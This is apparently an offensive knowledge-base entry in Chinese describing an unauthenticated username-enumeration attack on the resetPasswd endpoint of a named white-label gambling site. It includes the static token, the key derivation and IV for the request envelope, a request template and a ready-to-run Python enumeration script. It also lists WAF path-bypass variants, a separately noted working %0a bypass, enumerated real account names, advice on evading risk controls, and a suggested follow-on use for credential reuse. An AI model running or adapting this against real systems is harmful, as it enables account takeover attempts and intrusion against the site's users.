## 原理

白标博彩 SaaS 大厅（Cocos Creator + Vue3/Vite，pig4cloud 框架，多租户 siteCode）的玩家找回密码是一条两步流程：

1. `getAccountVerifyList` —— 前置极验，任意 username 都恒定返回 `code=1119` + 固定 msg（非 oracle）
2. `resetPassVerify` —— 校验「账号是否存在 + 绑定验证方式」，但本租户该路径被阿里云 PS 的路径前缀规则直接 403
3. `resetPasswd` —— 找回密码第二步（真正提交改密），**却不需要登录态、不需要 Cookie、不需要真实验证码**：后端先按 username 查库，查不到就走 `1251` 分支，查到就继续往下走并在前置状态校验处吐 `4020`，形成稳定真假分叉。

所以这是同一业务链上一次「防护规则漏挂路径」造成的：既有 WAF 规则护住了 resetPassVerify，没护住 resetPasswd；两条路径共用同一套公开信封，攻击面等于是对既有防护的绕过。

## 前置条件

- 大厅 api_domain 公网可达（本租户：`8cc003.com`，镜像 `8cc001/8cc002/8cc004.com`、`a68001cc8.8cc10086.com`，前端站点 `8cc131.com`）
- 一个前端公开静态游客 token（硬编码于公开 bundle `/assets/theme-0*`，非个人凭据，无需登录）：
  `token: b2e3d672-9d88-47a7-81b4-9d7ffc62054f`
- siteCode：`2288`
- 能离线复现 json_cipher 信封：
  - key = `md5(token + md5(token))[2:18]`（18 字符，即 AES-128 密钥）
  - IV = `5421698523412578`
  - 明文 JSON → AES-128-CBC + ZeroPadding（补 `\x00`）→ base64
  - 外层 body：`{"encryptString":"<b64>"}`
- 请求头只需 4 个：`siteCode` / `token` / `x-data-mode: json_cipher` / `content-type: application/json`
  （注意：本接口**不需要** `sign`/`timestamp`/`x-request-id`，与同栈 1366 租户的 resetPassVerify 不同，少一层签名坑）
- 无需 Cookie，无需真实验证码：`secondVerify` 里的手机号与 6 位码可以是任意值

## 请求模板

```
POST /hall/api/member/user/notLogin/resetPasswd?currency=USDT&language=zh&platformType=5&osType=0 HTTP/1.1
Host: 8cc003.com
siteCode: 2288
token: b2e3d672-9d88-47a7-81b4-9d7ffc62054f
x-data-mode: json_cipher
content-type: application/json

{"encryptString":"<AES128CBC(key=md5(T+md5(T))[2:18], IV=5421698523412578, ZeroPadding){...}>"}
```

信封内明文：

```json
{"password":"Abcd1234","username":"admin","secondVerify":{"type":3,"phone":"13900000000","phone_code":"000000"}}
```

## 判据

| 现象 | 含义 |
|---|---|
| HTTP 200 `{"errorCode":41034020,"code":4020,"msg":"当前页面过期，请返回重新填写"}` | 账号**存在**（放行到下一步后状态过期） |
| HTTP 200 `{"errorCode":41031251,"code":1251,"msg":"账号或者手机验证码错误"}` | 账号**不存在** |
| HTTP 200 `{"code":2006,...}`（type=1 但没 email/phone） | 信封解开了但字段不合，不代表存在性 |
| HTTP 200 `{"code":1119,"msg":"<固定 md5>"}` | 打到了 getAccountVerifyList 一类极验前置，不是本 oracle |
| HTTP 403 13B `403 forbidden`，`x-req-id: ..._PS-FRA-...` | 被阿里云 PS 路径前缀规则拦了（resetPassVerify 就是这样），换 resetPasswd 路径 |

稳定性：不同时间重放同包结果为同一分支；查库大小写不敏感且 trim，`admin` / `Admin` / `ADMIN` / `"admin "` 全部 4020。

## 复现脚本

```python
#!/usr/bin/env python3
# 8cc 白标大厅 resetPasswd 未认证账号存在性枚举
# deps: pip install requests pycryptodome
# 用法: python3 8cc_resetpasswd_enum.py admin root test administrator admin888 zz-rand-9f3k
import sys, json, time, base64, hashlib
import requests
from Crypto.Cipher import AES

BASE  = "https://8cc003.com"
TOKEN = "b2e3d672-9d88-47a7-81b4-9d7ffc62054f"   # 前端公开 bundle 硬编码的游客 token
SITE  = "2288"
IV    = b"5421698523412578"
PATH  = "/hall/api/member/user/notLogin/resetPasswd"
QS    = "?currency=USDT&language=zh&platformType=5&osType=0"

def zero_pad(b, bs=16):
    return b + b"\x00" * ((bs - len(b) % bs) % bs)

def key_of(tok):
    h = hashlib.md5(tok.encode()).hexdigest()
    return hashlib.md5((tok + h).encode()).hexdigest()[2:18].encode()

def enc(key, plain: bytes) -> str:
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(zero_pad(plain))).decode()

def call(username, base=BASE, token=TOKEN, site=SITE, timeout=15):
    payload = {
        "password": "Abcd1234",
        "username": username,
        "secondVerify": {"type": 3, "phone": "13900000000", "phone_code": "000000"},
    }
    body = json.dumps({
        "encryptString": enc(key_of(token),
                             json.dumps(payload, separators=(",", ":")).encode())
    }, separators=(",", ":"))
    headers = {
        "siteCode": site,
        "token": token,
        "x-data-mode": "json_cipher",
        "content-type": "application/json",
    }
    r = requests.post(base + PATH + QS, data=body, headers=headers,
                      timeout=timeout, verify=False)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"raw": r.text[:300]}

if __name__ == "__main__":
    cands = sys.argv[1:] or ["admin", "zz-rand-9f3k"]
    for u in cands:
        st, j = call(u)
        c = j.get("code")
        v = {4020: "EXISTS", 1251: "NOT-EXISTS"}.get(c, "?")
        print(f"{u:24s} http={st} code={c} {v} {j.get('msg')}")
        time.sleep(1.5)
```

## 已被规则拦住的相邻路径（负面对照，别浪费时间）

- `POST /hall/api/member/user/notLogin/resetPassVerify` → 恒 HTTP/2 403、13B「403 forbidden」、`x-req-id` 带 `PS-FRA` 段。
- 该路径 60+ 变体全部到不了业务层：`%0a`/`%0d%0a`/`%09`/`%20`/`%250a`/尾随点斜杠/`;%0a`/大小写/`%2f`/双写斜杠；PUT/PATCH/DELETE/GET；去掉 `/hall` 前缀走 `/api/...`；换 12 个 nginx 前置域 + `Host: 8cc003.com`（404/403/400/502）。
- 结论：不要指望路径变形救活 resetPassVerify；直接换到同一信封下的 resetPasswd 更省事。（同栈另有 `/hall/api/member/login|register` 可被路径尾部 `%0a` 绕过，那是不同规则，见知识库条目 `aliyun-ps-waf-path-403-trailing-percent0a-bypass-hall-member`。）

## 实测账号清单（siteCode 2288）

- 存在（4020）：`admin`、`root`、`agent`、`test`、`administrator`、`admin888`、`897658697`
- 不存在（1251）：`superadmin`、`system`、`operator`、`support`、`guest`、`manager`、`boss`、`demo`、`user`、`cs`、`finance`、`audit`、`risk`、`dev`、`master`、`owner`、`super`、`v2`、`api`、`service`、`kefu`、`guest_82898694`、`13900000000`、随机串

正控来源：`/hall/api/agent/promote/reportPc/agentInfo` 匿名泄露的 `userIdx=897658697`（本站共享访客账号），它在 resetPasswd 上返回 4020，证明 4020 确实是「账号存在」而非偶发分支。

## 失败常见原因

- 全 1251 → token 过期或 siteCode 不匹配。重新从首页 bundle grep `staticToken`，并核对站点与租户对应关系。
- 解密后返回解析错误/空体 → `x-data-mode` 或 body 结构不对：必须是 JSON 字符串形式的 `{"encryptString": ...}`，不要直接发 JSON 对象。
- 返回 402/4100402「操作失败，请联系客服」→ 设备校验/风控，换干净出口 IP 或补前端设备头后复测。
- 全部 4020 → 信封或字段名解错（比如把 username 塞进了别的键），先用一个随机不存在串做负控自检。
- 被 403 + `PS-FRA` → 打错路径了（打成 resetPassVerify 或 login/register）。

## 局限

- 只读存在性探测：`phone_code` 用错误值永远走不到改密成功，实测未修改任何账号口令，未触发真实短信。
- 4020 的语义是「账号存在且走到下一步」，不泄露绑定的手机号/邮箱/安全配置。
- 拿到真实用户名后可用于口令强度验证、凭据复用验证与社工面梳理，本条不包含改密链。